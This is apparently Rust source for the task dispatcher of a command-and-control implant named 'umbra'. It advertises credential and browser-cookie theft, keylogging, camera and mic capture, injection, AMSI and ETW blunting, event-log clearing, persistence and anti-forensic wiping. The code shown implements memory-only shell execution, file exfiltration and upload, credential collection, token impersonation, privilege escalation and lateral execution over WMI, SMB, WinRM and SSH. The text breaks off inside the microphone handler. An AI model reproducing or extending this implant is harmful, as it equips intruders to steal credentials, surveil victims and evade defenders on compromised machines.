//! Task execution.
//!
//! All command execution is memory-only from the implant's point of view: the
//! command is handed to the platform shell through a pipe, its output is read
//! back into the process, and nothing is staged on disk (no temp scripts, no
//! dropped binaries). File transfer tasks only touch paths the operator names.

use std::io::{BufRead, Read};
use std::process::{Command, Stdio};
use std::sync::mpsc;
use std::thread;
use std::time::{Duration, Instant};

use crate::sysinfo;
use crate::upk::{self, Value};

pub const MAX_OUTPUT: usize = 900 * 1024; // stay below the 1 MiB frame limit

/// The task kinds this implant can run *on this host*.
///
/// The list travels in the handshake metadata: the server refuses to queue
/// work an agent cannot do, so the operator learns what a host is capable of
/// before the task is sent instead of after it failed.
///
/// Every alias the dispatcher understands is listed as well, because the
/// server matches the exact name that was asked for: an operator who writes
/// "cat" must not be told that the host cannot read a file.
///
/// The list is the truth of this host, not of the implant family: a kind
/// is on it only where the dispatcher can really run it.  The kinds that
/// exist only on Windows -- the injection family, the suspension of a
/// process, the pivot protocols driven by wmic/sc/winrs, the event logs,
/// the direct syscalls, the blunting of AMSI and ETW -- are listed only
/// there; off Windows those arms answer an error that says so, and a
/// capability that ends in an error is a promise the host breaks.  The
/// senses of the desktop, the guide of the host and the wipe of the
/// traces run everywhere the implant ships, so they stand in the common
/// list.  The registry is a Windows key or a macOS defaults domain, the
/// ICMP tunnel rides the raw sockets of Unix, and the VPN cuts a TUN
/// device only Linux lets it cut: each is listed only where the
/// platform carries it.
pub fn capabilities() -> Vec<&'static str> {
    let mut caps: Vec<&'static str> = vec![
        "shell",
        "exec",
        "sysinfo",
        "recon",
        "pwd",
        "cwd",
        "ls",
        "tail",
        "hash",
        "download",
        "cat",
        "upload",
        "ps",
        "proc.kill",
        "sleep",
        "exit",
        "kill",
        "ping",
        "tunnel",
        "p2p",
        "bof",
        "ext",
        "creds",
        "token",
        "privesc",
        "persist",
        "unpersist",
        "persist.list",
        "persist.verify",
        "persist.migrate",
        "persist.health",
        "update",
        "screenshot",
        "clipboard",
        // The senses of the desktop: the window table, the clipboard
        // stream, the screen, the wireless profiles, the browsers, the
        // security software watching the machine, the USB devices and
        // the memory of a process.  Each reads the platform it is on
        // and says what it could not read there.
        "window.list",
        "clipboard.watch",
        "screen.stream",
        "wifi.profiles",
        "browser.creds",
        "browser.cookies",
        "av.survey",
        "usb.history",
        "proc.memory",
        "media.camera",
        "media.mic",
        "keylog",
        "keylog.file",
        "triage",
        "find",
        "netinfo",
        "session.open",
        "session.input",
        "session.close",
        "scan",
        "resolve",
        "env",
        "touch",
        "evade.report",
        "evade.posture",
        "evade.profile",
        "evade.shape",
        "evade.killswitch",
        "hygiene.memory",
        "hygiene.process",
        "ssh.exec",
        // AI Agent: post-exploitation suggestions.
        "ai.analyze",
        "ai.suggest",
        // ADCS: certificate template vulnerability detection (ESC1-ESC11).
        // The scan speaks LDAP, so any pivot can run it.
        "adcs.scan",
        "adcs.status",
        // Cloud & Container Escape: metadata SSRF, Docker/K8s vectors.
        "cloud.scan",
        "cloud.metadata",
        "container.escape",
        "cicd.supplychain",
        // LOTL / Phishing C2: third-party webhook channels and phishing server.
        "lotl.slack",
        "lotl.discord",
        "lotl.telegram",
        "lotl.status",
        "lotl.beacon",
        "lotl.rotate",
        "phish.server",
        // Hardware Payload: BadUSB, Rubber Ducky, Wi-Fi Pineapple.
        "hardware.ducky",
        "hardware.wifipineapple",
        "hardware.generate",
        "hardware.compile",
        "hardware.obfuscate",
        // The reconnaissance of the profiles, the map of the domain and the
        // suggestions that follow from the findings.
        "recon.suggest",
        "domain.map",
        // The loaders of the module ecosystem and the crypto the scripts
        // and the webassembly modules use.  A module that declares one of
        // them is only pushed to a host that has it.  (`crypto` has no
        // task of its own: it is the capability the interpreter checks.)
        "wasm",
        "script",
        "shellcode",
        "crypto",
        // The hunt: the indicators of the team, looked for on this host.
        "hunt.scan",
        // The tripwires: the canaries of the team, planted and looked at.
        "canary.plant",
        "canary.check",
        "baseline.look",
        // The guide of the host and the anti-forensic surface: what keeps
        // the implant alive here, what it left behind, and the wipe that
        // takes it away again, signed as it goes.
        "host.guide",
        "forensics.report",
        "forensics.timeline",
        "decommission",
        "wipe.survey",
        "wipe.run",
        "wipe.verify",
        "wipe.self",
        "wipe.all",
        "wipe.deadman",
        "wipe.deadman.status",
        "wipe.deadman.trigger",
    ];
    // What only Windows can do.  Off Windows the dispatcher answers
    // these kinds with an error that names the platform, so the server
    // is never told about them here.
    #[cfg(windows)]
    caps.extend([
        "inject",
        "inject.apc",
        "inject.hijack",
        "inject.hollow",
        "process.suspend",
        "process.resume",
        "process.token",
        "registry",
        "wmi.exec",
        "smb.exec",
        "winrm.exec",
        "dcom.exec",
        "ldap.query",
        "syscall.resolve",
        "syscall.list",
        "syscall.execute",
        "syscall.stub",
        "syscall.cache",
        "eventlog.clear",
        "eventlog.clear_all",
        "eventlog.clear_by_source",
        "eventlog.clear_before_time",
        "eventlog.delete_by_id",
        "eventlog.delete_by_ids",
        "eventlog.list",
        "eventlog.stats",
        "eventlog.status",
        "evasion.amsi",
        "evasion.etw",
    ]);
    // The registry of macOS is a defaults domain or a launchd job.
    #[cfg(target_os = "macos")]
    caps.extend(["registry"]);
    // The ICMP tunnel rides raw sockets, which Unix gives it.
    #[cfg(unix)]
    caps.extend([
        "icmp.send",
        "icmp.recv",
        "icmp.status",
        "icmp.heartbeat",
        "icmp.session",
    ]);
    // The VPN cuts a TUN device, and only Linux lets it.
    #[cfg(target_os = "linux")]
    caps.extend(["vpn"]);
    caps
}

pub struct Outcome {
    pub code: i64,
    pub out: Vec<u8>,
    pub err: String,
    /// Extra result fields (`total`, `eof`, `sha256`, ...). They are merged into
    /// the RESULT body, so the server and the operator can see transfer metadata
    /// without changing the message shape.
    pub extra: Vec<(&'static str, Value)>,
    /// The chunks of a streamed answer.
    ///
    /// A picture of the screen is bigger than a frame of the protocol, and a
    /// stream of them is bigger still.  The beacon sends every chunk as a
    /// partial result -- the task stays open while the chunks travel -- and
    /// the final result closes it.
    pub chunks: Vec<Vec<u8>>,
}

impl Outcome {
    pub fn ok(out: Vec<u8>) -> Self {
        Outcome {
            code: 0,
            out,
            err: String::new(),
            extra: Vec::new(),
            chunks: Vec::new(),
        }
    }
    pub fn err(code: i64, msg: impl Into<String>) -> Self {
        Outcome {
            code,
            out: Vec::new(),
            err: msg.into(),
            extra: Vec::new(),
            chunks: Vec::new(),
        }
    }
    /// Attach a metadata field to the result.
    pub fn with(mut self, key: &'static str, value: Value) -> Self {
        self.extra.push((key, value));
        self
    }
    pub fn to_value(&self, task_id: &str) -> Value {
        let mut fields = vec![
            ("id", upk::s(task_id)),
            ("code", upk::i(self.code)),
            ("out", upk::bin(&self.out)),
            ("err", upk::s(&self.err)),
        ];
        for (k, v) in &self.extra {
            fields.push((*k, v.clone()));
        }
        upk::map(fields)
    }
}

/// The answer of the forensics module.
///
/// The module returns the text of the report and the fields the server
/// keeps: the counters of the wipe, the number of the artefacts, the
/// entries of the persistence.
fn attested_answer(
    ctx: &Context,
    result: Result<(String, Vec<(&'static str, Value)>), String>,
) -> Outcome {
    match result {
        Ok((text, extra)) => {
            let bytes = text.into_bytes();
            // The attestation: the report is signed with the key of the
            // agent, so the operator keeps a proof of what the implant
            // removed even when the host is gone.
            let attest = crate::crypto::hmac_sha256(&ctx.psk, &attest_input(&bytes));
            let mut outcome =
                Outcome::ok(bytes).with("attest", upk::s(&crate::config::hex_encode(&attest)));
            for (key, value) in extra {
                outcome = outcome.with(key, value);
            }
            outcome
        }
        Err(e) => Outcome::err(1, e),
    }
}

/// The bytes the attestation is computed over.
///
/// The label is the domain separation of the framework: a signature
/// over a report is not a signature over a frame.
fn attest_input(report: &[u8]) -> Vec<u8> {
    let mut input = Vec::with_capacity(report.len() + 16);
    input.extend_from_slice(crate::crypto::LABEL_ATTEST);
    input.extend_from_slice(report);
    input
}

/// The result of a persistence task.
///
/// The report is what the operator reads; the entries are what the server
/// keeps, and the two counters are what turn a broken entry into an alert.
fn persistence(result: Result<crate::persist::Report, String>) -> Outcome {
    match result {
        Ok(report) => Outcome::ok(report.text.into_bytes())
            .with("persist", upk::arr(report.entries))
            .with("persist_total", upk::u(report.total))
            .with("persist_broken", upk::u(report.broken)),
        Err(e) => Outcome::err(1, e),
    }
}

/// An outcome with the extra fields of a report.
///
/// The evasion and the hygiene tasks return the fields they want the
/// server to keep; this is how they get into the result.
fn with_extra(outcome: Outcome, extra: Vec<(&'static str, Value)>) -> Outcome {
    let mut outcome = outcome;
    for (key, value) in extra {
        outcome = outcome.with(key, value);
    }
    outcome
}

fn shell_command(cmd: &str) -> Command {
    #[cfg(windows)]
    {
        let mut c = Command::new("cmd.exe");
        c.arg("/C").arg(cmd);
        c
    }
    #[cfg(not(windows))]
    {
        let mut c = Command::new("/bin/sh");
        c.arg("-c").arg(cmd);
        c
    }
}

/// Read a pipe to EOF but keep at most `MAX_OUTPUT` (+ a small slack) bytes.
///
/// Reading to EOF is not optional: a child that writes more than the pipe
/// buffer (~64 KiB) blocks inside `write()` and would never exit, so "wait for
/// exit, then read" deadlocks on exactly the commands operators care about
/// (`ps aux`, `ls -R`, `dmesg`).
fn drain<R: Read>(mut pipe: R) -> Vec<u8> {
    let mut kept = Vec::new();
    let mut chunk = [0u8; 8192];
    loop {
        match pipe.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => {
                let room = (MAX_OUTPUT + 4096).saturating_sub(kept.len());
                if room > 0 {
                    kept.extend_from_slice(&chunk[..n.min(room)]);
                }
            }
            Err(ref e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(_) => break,
        }
    }
    kept
}

fn truncate(mut v: Vec<u8>) -> Vec<u8> {
    if v.len() > MAX_OUTPUT {
        v.truncate(MAX_OUTPUT);
        v.extend_from_slice(b"\n[umbra: output truncated]\n");
    }
    v
}

/// Run a shell command with a hard timeout, capturing stdout+stderr.
///
/// Both pipes are drained by their own thread while the child runs; the main
/// thread only waits. Collecting the output afterwards is bounded, because a
/// background grandchild can keep a pipe open long after the child we spawned
/// has exited.
pub fn shell(cmd: &str, timeout_secs: u64) -> Outcome {
    if cmd.trim().is_empty() {
        return Outcome::err(1, "empty command");
    }
    let mut child = match shell_command(cmd)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(c) => c,
        Err(e) => return Outcome::err(127, format!("spawn failed: {e}")),
    };

    let (tx, rx) = mpsc::channel::<(usize, Vec<u8>)>();
    if let Some(out) = child.stdout.take() {
        let tx = tx.clone();
        thread::spawn(move || {
            let _ = tx.send((0, drain(out)));
        });
    }
    if let Some(err) = child.stderr.take() {
        let tx = tx.clone();
        thread::spawn(move || {
            let _ = tx.send((1, drain(err)));
        });
    }
    drop(tx);

    let limit = timeout_secs.max(1);
    let deadline = Instant::now() + Duration::from_secs(limit);
    let timed_out = loop {
        match child.try_wait() {
            Ok(Some(_)) => break false,
            Ok(None) => {
                if Instant::now() > deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    break true;
                }
                thread::sleep(Duration::from_millis(20));
            }
            Err(e) => {
                let _ = child.kill();
                return Outcome::err(1, format!("wait failed: {e}"));
            }
        }
    };

    let collect_for = if timed_out { 200 } else { 2000 };
    let collect_until = Instant::now() + Duration::from_millis(collect_for);
    let mut parts: [Option<Vec<u8>>; 2] = [None, None];
    for _ in 0..2 {
        let left = collect_until.saturating_duration_since(Instant::now());
        if left.is_zero() {
            break;
        }
        match rx.recv_timeout(left) {
            Ok((which, buf)) => parts[which] = Some(buf),
            Err(_) => break,
        }
    }
    let mut out = parts[0].take().unwrap_or_default();
    if let Some(err) = parts[1].take() {
        out.extend_from_slice(&err);
    }

    if timed_out {
        // Partial output is still evidence: return what the command produced
        // before it was killed instead of throwing it away.
        return Outcome {
            code: 124,
            out: truncate(out),
            err: format!("command timed out after {limit}s"),
            extra: Vec::new(),
            chunks: Vec::new(),
        };
    }

    let code = child
        .wait()
        .ok()
        .and_then(|s| s.code())
        .map(|c| c as i64)
        .unwrap_or(0);
    Outcome {
        code,
        out: truncate(out),
        err: String::new(),
        extra: Vec::new(),
        chunks: Vec::new(),
    }
}

/// Read one chunk of a file.
///
/// A whole file rarely fits in a frame (1 MiB body, 900 KiB output budget), so
/// transfers are chunked: the caller asks for a byte range and gets it back with
/// `total`, `offset`, `eof` and a SHA-256 of *this chunk* in the result, which is
/// what makes a multi-request transfer verifiable instead of hopeful.
pub fn download(path: &str, offset: u64, limit: u64) -> Outcome {
    if path.is_empty() {
        return Outcome::err(1, "download requires args.path");
    }
    let limit = limit.clamp(1, MAX_OUTPUT as u64) as usize;
    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(e) => return Outcome::err(1, format!("download {path}: {e}")),
    };
    if meta.is_dir() {
        return Outcome::err(1, format!("download {path}: is a directory"));
    }
    let total = meta.len();
    if offset > total {
        return Outcome::err(
            1,
            format!("download {path}: offset {offset} past end ({total})"),
        );
    }
    let mut file = match std::fs::File::open(path) {
        Ok(f) => f,
        Err(e) => return Outcome::err(1, format!("download {path}: {e}")),
    };
    if offset > 0 {
        use std::io::Seek;
        if let Err(e) = file.seek(std::io::SeekFrom::Start(offset)) {
            return Outcome::err(1, format!("download {path}: seek: {e}"));
        }
    }
    let mut buf = vec![0u8; limit];
    let mut read = 0usize;
    while read < buf.len() {
        match file.read(&mut buf[read..]) {
            Ok(0) => break,
            Ok(n) => read += n,
            Err(ref e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(e) => return Outcome::err(1, format!("download {path}: {e}")),
        }
    }
    buf.truncate(read);
    let digest = crate::crypto::sha256(&buf);
    let eof = offset.saturating_add(read as u64) >= total;
    Outcome::ok(buf)
        .with("total", upk::u(total))
        .with("offset", upk::u(offset))
        .with("eof", upk::bool_(eof))
        .with("sha256", upk::s(&crate::config::hex_encode(&digest)))
}

/// Write one chunk of a file at `offset`.
///
/// The first chunk (`offset == 0`) truncates, later chunks are written at their
/// offset, so a retried transfer cannot leave a half-old file behind. On the
/// final chunk the result carries the SHA-256 of the whole file, which the
/// caller compares with the local hash.
pub fn upload(path: &str, offset: u64, data: &[u8], eof: bool) -> Outcome {
    if path.is_empty() {
        return Outcome::err(1, "upload requires args.path");
    }
    use std::io::{Seek, Write};
    let mut file = match std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(offset == 0)
        .open(path)
    {
        Ok(f) => f,
        Err(e) => return Outcome::err(1, format!("upload {path}: {e}")),
    };
    if offset > 0 {
        if let Err(e) = file.seek(std::io::SeekFrom::Start(offset)) {
            return Outcome::err(1, format!("upload {path}: seek: {e}"));
        }
    }
    if let Err(e) = file.write_all(data) {
        return Outcome::err(1, format!("upload {path}: {e}"));
    }
    if let Err(e) = file.flush() {
        return Outcome::err(1, format!("upload {path}: flush: {e}"));
    }
    drop(file);

    let written = offset.saturating_add(data.len() as u64);
    let mut outcome = Outcome::ok(
        format!("wrote {} bytes at offset {offset} to {path}\n", data.len()).into_bytes(),
    )
    .with("written", upk::u(written))
    .with("eof", upk::bool_(eof));
    if eof {
        match std::fs::read(path) {
            Ok(whole) => {
                let digest = crate::crypto::sha256(&whole);
                outcome = outcome
                    .with("total", upk::u(whole.len() as u64))
                    .with("sha256", upk::s(&crate::config::hex_encode(&digest)));
            }
            Err(e) => return Outcome::err(1, format!("upload {path}: verify: {e}")),
        }
    }
    outcome
}

/// The context a task may need: the implant's identity and its C2 address.
///
/// Most tasks do not need it, but the ones that open a channel back to the
/// team server (a pivot callback, a peer link, the layer-3 tunnel) cannot
/// work without it.
#[derive(Clone)]
pub struct Context {
    /// The agent pre-shared key.
    pub psk: Vec<u8>,
    /// The implant identity.
    pub agent_id: String,
    /// The C2 address ("host:port").
    pub server: String,
    /// The endpoint of the layer-3 tunnel ("host:port"), if the beacon
    /// knows one.  The tunnel is a transport of its own.
    pub vpn_addr: String,
    /// Whether the implant prints what it is doing.
    pub verbose: bool,
    /// The environment a process that takes over the work of the implant
    /// inherits.  It carries the identity of the agent, so the new process
    /// keeps the task stream alive.
    pub handover: Vec<(String, String)>,
}

/// Read an argument that may arrive as text or as bytes.
///
/// The console sends a line of text, a script sends raw bytes, and the
/// implant does not care which one it got.
fn arg_bytes(args: &Value, key: &str) -> Vec<u8> {
    match args.get(key) {
        Some(Value::Bin(data)) => data.clone(),
        Some(Value::Str(text)) => text.as_bytes().to_vec(),
        _ => Vec::new(),
    }
}

/// Execute one task. `sleep`/`exit` are handled by the beacon loop itself, so
/// they are only reported here for completeness.
pub fn run(ctx: &Context, kind: &str, args: &Value) -> Outcome {
    match kind {
        "shell" | "exec" => {
            let cmd = args.str_or("cmd", "");
            let timeout = args.u64_or("timeout", 120);
            shell(&cmd, timeout)
        }
        "sysinfo" => Outcome::ok(sysinfo::report().into_bytes()),
        "recon" => {
            // Without a profile the recon answers the way it always did:
            // the host facts, the environment and the domain edges.  With a
            // profile (or with the checks named one by one) the task runs
            // the bundle and answers with the findings of the bundle.
            let profile = args.str_or("profile", "");
            let checks = args.str_list("checks");
            if profile.is_empty() && checks.is_empty() {
                Outcome::ok(recon_report().into_bytes())
            } else {
                match crate::profile::run(&profile, &checks) {
                    Ok(report) => {
                        let total = report.findings.len() as u64;
                        Outcome::ok(report.text().into_bytes())
                            .with("recon", report.to_value())
                            .with("recon_total", upk::u(total))
                    }
                    Err(e) => Outcome::err(1, e),
                }
            }
        }
        "recon.suggest" => {
            // The findings may travel with the task (the operator already
            // has them) or the implant collects them now.
            let mut findings = match args.get("findings") {
                Some(value) => crate::profile::findings_from_value(value),
                None => Vec::new(),
            };
            if findings.is_empty() {
                let profile = args.str_or("profile", "host");
                match crate::profile::run(&profile, &[]) {
                    Ok(report) => findings = report.findings,
                    Err(e) => return Outcome::err(1, e),
                }
            }
            let items = crate::profile::suggest(&findings);
            Outcome::ok(crate::profile::suggestions_text(&items).into_bytes())
                .with("suggestions", crate::profile::suggestions_value(&items))
        }
        "domain.map" => {
            // The path from the identity the implant runs as to the thing
            // the operator wants to reach.
            let target = args.str_or("target", "");
            let domain = crate::domain::collect();
            let found = crate::domain::paths(&domain, &target);
            let paths = upk::arr(
                found
                    .iter()
                    .map(|path| {
                        upk::map(vec![
                            ("text", upk::s(&path.text())),
                            (
                                "steps",
                                upk::arr(
                                    path.steps
                                        .iter()
                                        .map(|step| {
                                            upk::map(vec![
                                                ("kind", upk::s(&step.kind)),
                                                ("source", upk::s(&step.source)),
                                                ("target", upk::s(&step.target)),
                                            ])
                                        })
                                        .collect(),
                                ),
                            ),
                        ])
                    })
                    .collect(),
            );
            let count = found.len() as u64;
            Outcome::ok(crate::domain::map_report(&domain, &target).into_bytes())
                .with("domain_map", paths)
                .with("domain_paths", upk::u(count))
        }
        "pwd" | "cwd" => match std::env::current_dir() {
            Ok(p) => Outcome::ok(format!("{}\n", p.display()).into_bytes()),
            Err(e) => Outcome::err(1, format!("cwd: {e}")),
        },
        "ls" => {
            // The directory as the operator wants to see it: what it is,
            // who may touch it, how big it is and when it changed.
            let path = args.str_or("path", ".");
            let mut out = String::new();
            match std::fs::read_dir(&path) {
                Ok(entries) => {
                    let mut rows: Vec<(String, u64, String, String, String)> = Vec::new();
                    for entry in entries.flatten() {
                        let meta = entry.metadata().ok();
                        // as_ref() everywhere: the directory flag, the size
                        // and the timestamp are three readings of one
                        // Metadata, and the first one must not take it.
                        let kind = match meta.as_ref() {
                            Some(m) if m.is_dir() => "d",
                            _ => "-",
                        };
                        let size = meta.as_ref().map(|m| m.len()).unwrap_or(0);
                        let modified = meta
                            .as_ref()
                            .and_then(|m| m.modified().ok())
                            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
                            .map(|d| crate::proc::format_ts(d.as_secs() as i64))
                            .unwrap_or_else(|| "-".to_string());
                        rows.push((
                            kind.to_string(),
                            size,
                            modified,
                            mode_of(&entry.path()),
                            entry.path().display().to_string(),
                        ));
                    }
                    rows.sort();
                    for (kind, size, modified, mode, name) in rows {
                        out.push_str(&format!("{kind} {mode} {size:>12} {modified} {name}\n"));
                    }
                    Outcome::ok(out.into_bytes())
                }
                Err(e) => Outcome::err(1, format!("ls {path}: {e}")),
            }
        }
        "tail" => {
            // The last lines of a file: what a log says right now.
            let path = args.str_or("path", "");
            let lines = args.u64_or("lines", 20) as usize;
            match std::fs::File::open(&path) {
                Ok(file) => {
                    let reader = std::io::BufReader::new(file);
                    let mut kept: std::collections::VecDeque<String> =
                        std::collections::VecDeque::new();
                    for line in reader.lines() {
                        let line = match line {
                            Ok(l) => l,
                            Err(_) => break,
                        };
                        if kept.len() >= lines {
                            kept.pop_front();
                        }
                        kept.push_back(line);
                    }
                    let mut out = String::new();
                    for line in kept {
                        out.push_str(&line);
                        out.push('\n');
                    }
                    Outcome::ok(out.into_bytes())
                }
                Err(e) => Outcome::err(1, format!("tail {path}: {e}")),
            }
        }
        "hash" => {
            // The digest of a file, so the operator can compare it with a
            // published one.
            let path = args.str_or("path", "");
            match std::fs::read(&path) {
                Ok(data) => {
                    let digest = crate::config::hex_encode(&crate::crypto::sha256(&data));
                    let size = std::fs::metadata(&path).map(|m| m.len()).unwrap_or(0);
                    Outcome::ok(format!("sha256 {digest} {size} {path}\n").into_bytes())
                }
                Err(e) => Outcome::err(1, format!("hash {path}: {e}")),
            }
        }
        "download" | "cat" => {
            let path = args.str_or("path", "");
            let offset = args.u64_or("offset", 0);
            let limit = args.u64_or("limit", MAX_OUTPUT as u64);
            download(&path, offset, limit)
        }
        "upload" => {
            let path = args.str_or("path", "");
            let data = args.bin_or("data", b"");
            let offset = args.u64_or("offset", 0);
            let eof = args.bool_or("eof", true);
            upload(&path, offset, &data, eof)
        }
        "ps" => match crate::proc::list() {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "proc.kill" => match crate::proc::kill(&args) {
            Ok(text) => Outcome::ok(text.into_bytes()),
            Err(e) => Outcome::err(1, e),
        },
        "sleep" => Outcome::ok(b"sleep interval updated\n".to_vec()),
        "exit" | "kill" => Outcome::ok(b"beacon exiting\n".to_vec()),
        "ping" => Outcome::ok(b"pong\n".to_vec()),

        // ---- pivoting -------------------------------------------------
        "tunnel" => open_tunnel(ctx, args),
        "p2p" => peer_link(ctx, args),

        // ---- in-memory execution ---------------------------------------
        "bof" => run_module(args),
        "ext" => run_module(args),
        "wasm" => run_module_as(args, Some("wasm")),
        "script" => run_module_as(args, Some("script")),
        "shellcode" => run_module_as(args, Some("shellcode")),
        "inject" => inject(ctx, args),
        // ---- identity, credentials and privilege -------------------------
        //
        // The credential collection answers with a structured result: every
        // piece of material is a record with a kind, a source, an account
        // and a confidence.  The secret itself only travels when the
        // operator asked for it, so the event stream of the server never
        // carries a secret nobody wanted.
        "creds" => {
            let mode = args.str_or("mode", "vault");
            let raw = args.bool_or("raw", false);
            match crate::creds::collect(&mode, raw, args) {
                Ok(collected) => {
                    let total = collected.entries.len() as u64;
                    Outcome::ok(collected.report(raw).into_bytes())
                        .with("creds", collected.to_value(raw))
                        .with("creds_total", upk::u(total))
                        .with("creds_counts", collected.counts_value())
                }
                Err(e) => Outcome::err(1, e),
            }
        }
        // The token work has four modes: list the tokens of the host,
        // impersonate one of them for the next task, become one of them
        // for good, and go back to the identity of the implant.
        "token" => {
            let mode = args.str_or("mode", "list");
            match mode.as_str() {
                "list" => match crate::post::tokens(token_session(args)) {
                    Ok(tokens) => {
                        let mut out = String::new();
                        out.push_str(&format!(
                            "{:<8} {:<20} {:<32} {}\n",
                            "PID", "PROCESS", "ACCOUNT", "SESSION"
                        ));
                        let value = upk::arr(
                            tokens
                                .iter()
                                .map(|token| {
                                    upk::map(vec![
                                        ("pid", upk::u(token.pid as u64)),
                                        ("process", upk::s(&token.process)),
                                        ("account", upk::s(&token.account)),
                                        ("session", upk::u(token.session as u64)),
                                    ])
                                })
                                .collect(),
                        );
                        for token in &tokens {
                            out.push_str(&format!(
                                "{:<8} {:<20} {:<32} {}\n",
                                token.pid, token.process, token.account, token.session
                            ));
                        }
                        Outcome::ok(out.into_bytes())
                            .with("tokens", value)
                            .with("tokens_total", upk::u(tokens.len() as u64))
                    }
                    Err(e) => Outcome::err(1, e),
                },
                "impersonate" | "become" => {
                    let pid = peer_pid(args).unwrap_or(0);
                    if pid == 0 {
                        return Outcome::err(1, "token: the mode needs the pid of the process");
                    }
                    let one_shot = mode == "impersonate";
                    match crate::post::impersonate(pid, one_shot) {
                        Ok(identity) => Outcome::ok(
                            format!("the implant is now {}\n", identity.account).into_bytes(),
                        )
                        .with("identity", upk::s(&identity.account))
                        .with("identity_session", upk::u(identity.session as u64))
                        .with("identity_one_shot", upk::bool_(one_shot)),
                        Err(e) => Outcome::err(1, e),
                    }
                }
                "restore" => match crate::post::restore() {
                    Ok(()) => Outcome::ok("the implant is itself again\n".as_bytes().to_vec())
                        .with("identity", upk::s("")),
                    Err(e) => Outcome::err(1, e),
                },
                other => Outcome::err(1, format!("token: unknown mode {other:?}")),
            }
        }
        // Every escalation is reported on its own: the technique, the
        // outcome and what it changed on the host.
        "privesc" => match crate::post::privesc(&args.str_or("mode", "privileges")) {
            Ok(escalation) => {
                let value = upk::arr(
                    escalation
                        .attempts
                        .iter()
                        .map(|attempt| {
                            upk::map(vec![
                                ("technique", upk::s(&attempt.technique)),
                                ("outcome", upk::s(&attempt.outcome)),
                                ("detail", upk::s(&attempt.detail)),
                                (
                                    "side_effects",
                                    upk::arr(
                                        attempt
                                            .side_effects
                                            .iter()
                                            .map(|effect| upk::s(effect))
                                            .collect(),
                                    ),
                                ),
                            ])
                        })
                        .collect(),
                );
                let total = escalation.attempts.len() as u64;
                Outcome::ok(escalation.report.into_bytes())
                    .with("escalations", value)
                    .with("escalations_total", upk::u(total))
            }
            Err(e) => Outcome::err(1, e),
        },

        // ---- remote execution --------------------------------------------
        //
        // The command runs on a remote host, driven from the pivot that
        // holds the path to it.  The output comes back through the same
        // pivot, and the task that carries it names the target.
        "wmi.exec" | "smb.exec" | "winrm.exec" | "dcom.exec" | "ldap.query" | "ssh.exec" => {
            match crate::remote::Request::from_kind(kind, args) {
                Ok(request) => {
                    let protocol = request.protocol.clone();
                    let target = request.target.clone();
                    match crate::remote::execute(&request) {
                        Ok(report) => Outcome::ok(report.text().into_bytes())
                            .with("remote_protocol", upk::s(&protocol))
                            .with("remote_target", upk::s(&target)),
                        Err(e) => Outcome::err(1, e),
                    }
                }
                Err(e) => Outcome::err(1, e),
            }
        }

        // ---- persistence -------------------------------------------------
        //
        // The persistence manager owns the whole lifecycle: it installs a
        // technique, verifies that it is really there, lists what is on the
        // host, moves from one technique to another and takes everything away
        // again.  The entries travel with the result, so the server knows
        // what is installed on every host.
        "persist" => persistence(crate::persist::install(&args)),
        "unpersist" => persistence(crate::persist::remove(&args)),
        "persist.list" => persistence(crate::persist::list(&args)),
        "persist.verify" => persistence(crate::persist::verify(&args)),
        "persist.migrate" => persistence(crate::persist::migrate(&args)),
        "persist.health" => persistence(crate::persist::health(&args)),
        "evade.report" => {
            let (text, extra) = crate::evade::posture_report();
            with_extra(Outcome::ok(text.into_bytes()), extra)
        }
        "evade.posture" => match crate::evade::set_posture(&args) {
            Ok((text, extra)) => with_extra(Outcome::ok(text.into_bytes()), extra),
            Err(e) => Outcome::err(1, e),
        },
        "evade.profile" => match crate::evade::set_profile(&args) {
            Ok((text, extra)) => with_extra(Outcome::ok(text.into_bytes()), extra),
            Err(e) => Outcome::err(1, e),
        },
        "evade.shape" => match crate::evade::set_shaping(&args) {
            Ok((text, extra)) => with_extra(Outcome::ok(text.into_bytes()), extra),
            Err(e) => Outcome::err(1, e),
        },
        "evade.killswitch" => match crate::evade::set_killswitch(&args) {
            Ok((text, extra)) => with_extra(Outcome::ok(text.into_bytes()), extra),
            Err(e) => Outcome::err(1, e),
        },
        "hygiene.memory" => match crate::hygiene::memory(&args) {
            Ok((text, extra)) => with_extra(Outcome::ok(text.into_bytes()), extra),
            Err(e) => Outcome::err(1, e),
        },
        // The guide: what keeps the implant alive on this host, and what
        // stops it.  On a desktop it is the power of the machine, the
        // presence of the person in front of it and the persistence that
        // is installed; on a phone it is the rules of the manufacturer.
        "host.guide" => Outcome::ok(crate::evade::guide().into_bytes()),
        // The window of the phone is the job of the phone implant: the
        // desktop has no accessibility service to look through, and it
        // says so instead of pretending that nothing happened.
        "ui.screen" | "ui.tap" | "ui.text" | "ui.scroll" | "ui.global" | "ui.events" => {
            Outcome::err(2, "the window of the phone needs the phone implant")
        }
        // The senses of the phone are the job of the phone implant: a
        // desktop has no radio, no camera and no address book, and it
        // says so instead of pretending that nothing happened.
        "gps.locate" | "wifi.dump" | "bluetooth.scan" | "contacts.dump" => Outcome::err(
            2,
            "the senses of the phone need the phone implant; the saved networks of the \
                 desktop are wifi.profiles",
        ),
        "sms.dump" | "call.logs" | "emulator.detect" => {
            Outcome::err(2, "the senses of the phone need the phone implant")
        }
        // The watchers of the phone watch a phone: the desktop has no
        // message broadcast and no clipboard of the platform.
        "sms.watch" | "clipboard.sniff" => {
            Outcome::err(2, "the watchers of the phone need the phone implant")
        }
        // The camera and the microphone of the desktop, through the
        // capture tools of the system: a frame as a picture, a few
        // seconds of sound as WAV.  A machine without the tools says
        // which ones were tried instead of inventing media.
        "media.camera" => {
            let device = args.str_or("device", "");
            let device = if device.is_empty() {
                None
            } else {
                Some(device)
            };
            match crate::senses::camera_frame(device.as_deref()) {
                Ok(frame) => {
                    let total = frame.len() as u64;
                    Outcome::ok(frame)
                        .with("format", upk::s("mjpeg"))
                        .with("bytes", upk::u(total))
                }
                Err(e) => Outcome::err(1, e),
            }
        }
        "media.mic" => {
            let device = args.str_or("device", "");
            let device = if device.is_empty() {
                None
            } else {
